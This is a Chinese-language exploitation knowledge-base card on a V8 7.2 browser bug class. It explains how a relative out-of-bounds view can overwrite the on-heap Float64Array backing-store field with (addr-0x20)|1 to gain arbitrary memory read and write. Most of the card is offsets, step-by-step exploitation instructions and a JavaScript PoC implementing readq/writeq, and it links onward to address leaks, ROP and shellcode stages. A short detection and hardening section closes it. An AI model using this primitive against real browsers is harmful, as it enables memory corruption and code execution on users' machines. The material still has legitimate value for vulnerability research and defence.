---
id: binary-pwn-browser-v8-onheap-float64array-backingstore-base-pointer-arb-rw
title: V8 相对 OOB 改堆上 Float64Array 的 backing store 字段（elements 对象 +0x10）为 (addr-0x20)|1：new Float64Array(7) 直接堆内分配，g4[0] 即任意地址读写
type: scenario
domain: binary
path: binary/pwn/browser
technique: onheap-float64array-elements-base-pointer-overwrite-arb-rw
tags:
- binary
- pwn
- browser
- v8
- oob
- jstypedarray
- float64array
- backing-store
- arbitrary-read-write
- tagged-value
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1397
  verified_at: '2026-12-19T23:07:31+08:00'
  notes: 已对照原文与图 02-06/10/11 核对：JSTypedArray(0x93f18ac9e49) 字段布局与 DebugPrint（map FLOAT64_ELEMENTS、elements 0x93f18ac9ed1、buffer 0x93f18ac9e91、byte_length 0x38、length 7）、FixedFloat64Array 对象 0x93f18ac9ed0 的 +0x10 字段、5.5 位于 0x93f18ac9ef0、ab_off=26/ab_backing_store_off=ab_off+0x15、readq/writeq 伪代码与 (addr-0x20)|1 写法、修改后 0x93f18ac9ee0=0x93f11611269（图 11）均与原文/截图一致。已修正图号：DebugPrint 为图 05（原写 02/06/08），同步 staging。未复现
url: /docs/binary/pwn/browser/binary-pwn-browser-v8-onheap-float64array-backingstore-base-pointer-arb-rw/
draft: false
kb_aliases:
- new Float64Array(7) 的 backing store 在 elements 对象 +0x10
- elements +0x10 字段写 (addr-0x20)|1
- ab_off 26 byte_length 0x38 校验
- g2[ab_off+5] f2smi 0x38 与 g2[ab_off+6] 7
- on-heap FixedFloat64Array base pointer
- readq writeq 任意地址读写
---

## 一句话结论

在相对越界视图 g2 里紧邻放置 `g4 = new Float64Array(7)`（V8 7.2 对 `new Float64Array(n)` 直接在堆内分配 elements 与 backing store）；用 `g2[ab_off+5]==0x38`（byte_length 56）与 `g2[ab_off+6]==7`（length）确认 JSTypedArray 位置后，找到其 elements 对象（FixedFloat64Array）起始 +0x10 处的 backing store 字段（值为带 tag 的 0x…ed1，元素数据从该对象 +0x20 开始），把字段写成 `(addr-0x20)|1`，`g4[0]` 的读写就落在地址 addr 上，得到任意地址读写（readq/writeq）。

## 原理

- **对象位置**：在 g2 的越界窗口内放置 `g4 = new Float64Array(7)`，`ab_off = 26`（由实测确定）即 g2 视图里 JSTypedArray 对象起始槽。原文字节布局（图 02/05/06，DebugPrint 与 gdb 一致）：JSTypedArray @0x93f18ac9e49 → g2[26] map FLOAT64_ELEMENTS、g2[27] properties、g2[28] elements → 0x93f18ac9ed1、g2[29] buffer → 0x93f18ac9e91、g2[30] byte_offset=0、g2[31] byte_length=0x38、g2[32] length=7<<32（Smi 7）。
- **位置校验**：`if (g2[ab_off+5].f2smi() != 0x38n || g2[ab_off+6].f2smi() != 0x7n) throw 'array buffer not at expected location';` —— f2smi 把 double 位模式右移 32 位还原 Smi 数值（byte_length 56=7×8、length 7 是稳定指纹）。
- **堆上 backing store**：该版本 `new Float64Array(7)` 没有显式 `new ArrayBuffer`，ArrayBuffer 也在堆内（DebugPrint buffer: 0x93f18ac9e91），elements 是 FixedFloat64Array[7]（对象 @0x93f18ac9ed0：map、length 7<<32）。其对象 +0x10（0x93f18ac9ee0）处字段值为 0x93f18ac9ed1——带 tag 的元素区指针（与 JSTypedArray 的 elements 字段同值）；元素数据从对象 +0x20（0x93f18ac9ef0）开始，存着 g4[0]=5.5（0x4016000000000000，图 03）。
- **定位数据区**：`const ab_backing_store_off = ab_off + 0x15;` 指向 g4 数据区第一个槽（g2[47]=g4[0]）；写 `g4[0]=5.5` 后由 `g2[ab_backing_store_off] == g4[0]` 确认（否则 throw 'array buffer backing store not at expected location'）。存放数据基址的字段在其前 2 个槽 `g2[ab_backing_store_off-2]`（= elements 对象 +0x10；gdb 命令 `x/20gx 0x93f18ac9e49-1+(0x15)*8-2*8` 即 0x93f18ac9ee0，图 10）。
- **改写公式**：数据起点 = (字段值 - 1) + 0x20（去 tag 后加 0x20 对象头）。字段写 `(addr-0x20)|1` 时，数据起点 = ((addr-0x20)|1 - 1) + 0x20 = addr（addr 为 8 字节对齐偶地址；若传带 tag 的奇数地址 addr，则落在 addr-1 对齐处）。因此 `g4[0]` 读/写就是 addr 处的 8 字节。
- **为什么 `|1`**：V8 Tagged Value 机制——末位置 1 才能表示 HeapObject 指针（原文注释）。写 `addr-0x20` 后补 tag 位，等价于把字段伪造成指向「数据在 +0x20」的对象指针。
- **readq/writeq**：先取 `old = g2[ab_off+2]`（该槽与 backing store 字段原值同为带 tag 指针），写 `g2[ab_backing_store_off-2] = (addr-0x20n|1n).i2f()`，读 `g4[0].f2i()` 或写 `g4[0] = val.i2f()`，最后把 old 写回 `g2[ab_off+2]`。原文实证：读 `Array_addr + 6*8` 时字段被改为 0x93f11611269（图 11），g4[0] 读出 0x000001db14a8c821（Array 的 Code 指针）。
- **与常见布局的差异**：常见 `let ab = new ArrayBuffer(20); let f64 = new Float64Array(ab);` 的 backing store 指针在 JSArrayBuffer 对象里；`new Float64Array(7)` 直接在堆内分配 elements/backing store，需从 elements 对象 +0x10 找字段（原文作者称第一次见直接 new Float64Array 的）。

## 触发条件

- 已能通过相对越界视图（g2，见关联卡）读写相邻堆对象。
- `g4 = new Float64Array(7)` 与 g2 对象在同一分配序列，落在 g2 的 1024 槽窗口内；ab_off / ab_backing_store_off 由实测（%DebugPrint/gdb）确定。
- V8 7.2.0 candidate 无指针压缩 d8（带 tag 的 64 位指针；Smi 编码 v<<32）；不同版本对象布局/偏移会变。
- 具备 f2i/i2f/f2smi 辅助函数（Float64Array/BigUint64Array 或 ArrayBuffer 双视图）。

## 利用步骤

1. 在优化函数里分配 `g4 = new Float64Array(7)`（位于 g2 之后、g2 相对越界可覆盖到），实测 `ab_off`（本例 26）。
2. 校验：`g2[ab_off+5].f2smi()==0x38`（byte_length 56）且 `g2[ab_off+6].f2smi()==7`（length）。
3. `g4[0]=5.5`，确认 `g2[ab_off+0x15]==g4[0]`（数据区第一槽在 ab_off+0x15）；backing store 字段在 `g2[ab_off+0x15-2]`（= elements 对象 +0x10）。
4. 实现 readq(addr)/writeq(addr,val)：把该字段写成 `(addr-0x20)|1`，经 `g4[0]` 读写 8 字节。
5. 用 readq 读 JSFunction/Code 等对象字段做地址泄露（见关联卡）；用 writeq 写栈上 ROP（见关联卡）。

## PoC

```javascript
const ab_off = 26;
const ab_backing_store_off = ab_off + 0x15;

function setup() {
  // ... 先由相对 OOB 把 g2 的 elements length 改为 1024 ...
  g4 = new Float64Array(7);
  if (g2[ab_off+5].f2smi() != 0x38n || g2[ab_off+6].f2smi() != 0x7n)
    throw 'array buffer not at expected location';
  g4[0] = 5.5;
  if (g2[ab_backing_store_off] != g4[0])
    throw 'array buffer backing store not at expected location';
}

function readq(addr) {
  let old = g2[ab_off+2];
  g2[ab_backing_store_off-2] = (addr-0x20n|1n).i2f();
  let q = g4[0];
  g2[ab_off+2] = old;
  return q.f2i();
}
function writeq(addr, val) {
  let old = g2[ab_off+2];
  g2[ab_backing_store_off-2] = (addr-0x20n|1n).i2f();
  g4[0] = val.i2f();
  g2[ab_off+2] = old;
}
```

说明：`g2[ab_off+2]` 与 backing store 字段原值同为带 tag 的元素指针（0x…ed1），读/写前后保存并恢复；i2f/f2i/f2smi 为 BigInt 与 double 位模式互转（`(1024).smi2f()` 一类命名见原文）。

## 变体与关联

- **同源思路（控制 TypedArray 数据指针）**：[[binary-pwn-browser-v8-fake-array-jstypedarray-dataptr-aar-aaw]]（指针压缩 V8，用 fakeobj 改 JSTypedArray 对象内 base_pointer/external_pointer，data_ptr = base_pointer + external_pointer）；[[binary-pwn-browser-v8-oob-double-array-arraybuffer-backingstore-jit-rwx-shellcode]]（改 ArrayBuffer 对象内 backing_store，+1 定位）；[[binary-pwn-browser-v8-array-from-oob-spray-backingstore-heap-scan-libc-environ-stack-spray-rop]]。
- **本卡区别**：无指针压缩、无显式 ArrayBuffer 对象，`new Float64Array(7)` 的堆上 backing store 字段位于 elements（FixedFloat64Array）对象 +0x10，写 `(addr-0x20)|1`、数据起点 +0x20；无需 addrof/fakeobj，直接借相对 OOB 改写。
- **前置**：[[binary-pwn-browser-v8-range-double-precision-max-safe-integer-checkbounds-oob]]（OOB 起点；中间「改相邻数组 elements length 为 1024 得相对 OOB」的步骤与该系已有卡同型，未另建卡）。
- **后继**：[[binary-pwn-browser-v8-chrome-builtin-trampoline-cxa-finalize-got-libc-environ-leak]]（用 readq 做 Chrome 基址/libc/栈泄露）、[[binary-pwn-browser-v8-retn-sled-stack-rop-mprotect-shellcode]]（用 writeq 铺 ROP）。
- **边界**：偏移依赖 V8 版本与堆布局（ab_off=26、+0x15、+0x10 均需实测）；开启指针压缩的版本 Smi 编码与对象布局不同；生产 Chrome 沙箱下还需逃逸。

## 检测与防御

- **检测**：FixedFloat64Array 对象内 +0x10 字段被改写为 `(addr-0x20)|1` 形态的非原生指针；g4[0] 读出的「double」实为指针/代码地址；TypedArray 访问落在非自身数据区。
- **加固**：开启指针压缩与 V8 沙箱使 64 位原始指针不可直接写入/使用；W^X 与 CFI；升级修复前置 JIT 缺陷；对 TypedArray elements/backing store 做完整性校验（VERIFY_HEAP）。
